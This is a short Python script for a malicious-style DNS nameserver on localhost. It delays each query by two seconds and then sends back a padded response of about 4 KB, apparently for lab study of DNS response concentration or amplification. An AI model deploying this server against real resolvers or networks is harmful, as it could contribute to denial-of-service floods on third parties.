#!/usr/bin/env python3
import socket
import struct
import threading
import time
import logging

logging.basicConfig(level=logging.INFO, format="[NS-DELAY %(asctime)s] %(message)s", datefmt="%H:%M:%S")

LISTEN_ADDR   = "127.0.0.1"
LISTEN_PORT   = 5353
HOLD_SECONDS  = 2.0
TARGET_RESPONSE_BYTES = 4096

def build_large_dns_response(query_data: bytes) -> bytes:
    if len(query_data) < 12: return b""
    txid = query_data[:2]
    ptr = 12
    try:
        while ptr < len(query_data):
            label_len = query_data[ptr]
            if label_len == 0:
                ptr += 1
                break
            ptr += label_len + 1
        question_end = ptr + 4
        question_section = query_data[12:question_end]
    except: return b""

    flags = struct.pack("!H", 0x8580)
    qdcount = struct.pack("!H", 1)
    overhead = 12 + len(question_section) + 11
    num_answers = (TARGET_RESPONSE_BYTES - overhead) // 16
    num_answers = max(0, min(num_answers, 250))
    ancount = struct.pack("!H", num_answers)
    nscount = struct.pack("!H", 0)
    arcount = struct.pack("!H", 1)
    header = txid + flags + qdcount + ancount + nscount + arcount
    answer_section = b""
    for i in range(num_answers):
        answer_section += b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + struct.pack("!BBBB", 10, 30, 0, i % 256)
    opt_rr = b"\x00" + struct.pack("!HHIH", 41, 4096, 0, 0)
    return header + question_section + answer_section + opt_rr

def handle_query(sock, data, addr):
    logging.info(f"[ACCUMULATE] Query from {addr} — holding for {HOLD_SECONDS}s")
    time.sleep(HOLD_SECONDS)
    response = build_large_dns_response(data)
    if response:
        sock.sendto(response, addr)
        logging.info(f"[CONCENTRATE] Released {len(response)}-byte response to {addr}")

def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((LISTEN_ADDR, LISTEN_PORT))
    logging.info(f"Delay nameserver listening on {LISTEN_ADDR}:{LISTEN_PORT}")
    while True:
        data, addr = sock.recvfrom(65535)
        threading.Thread(target=handle_query, args=(sock, data, addr), daemon=True).start()

if __name__ == "__main__":
    main()
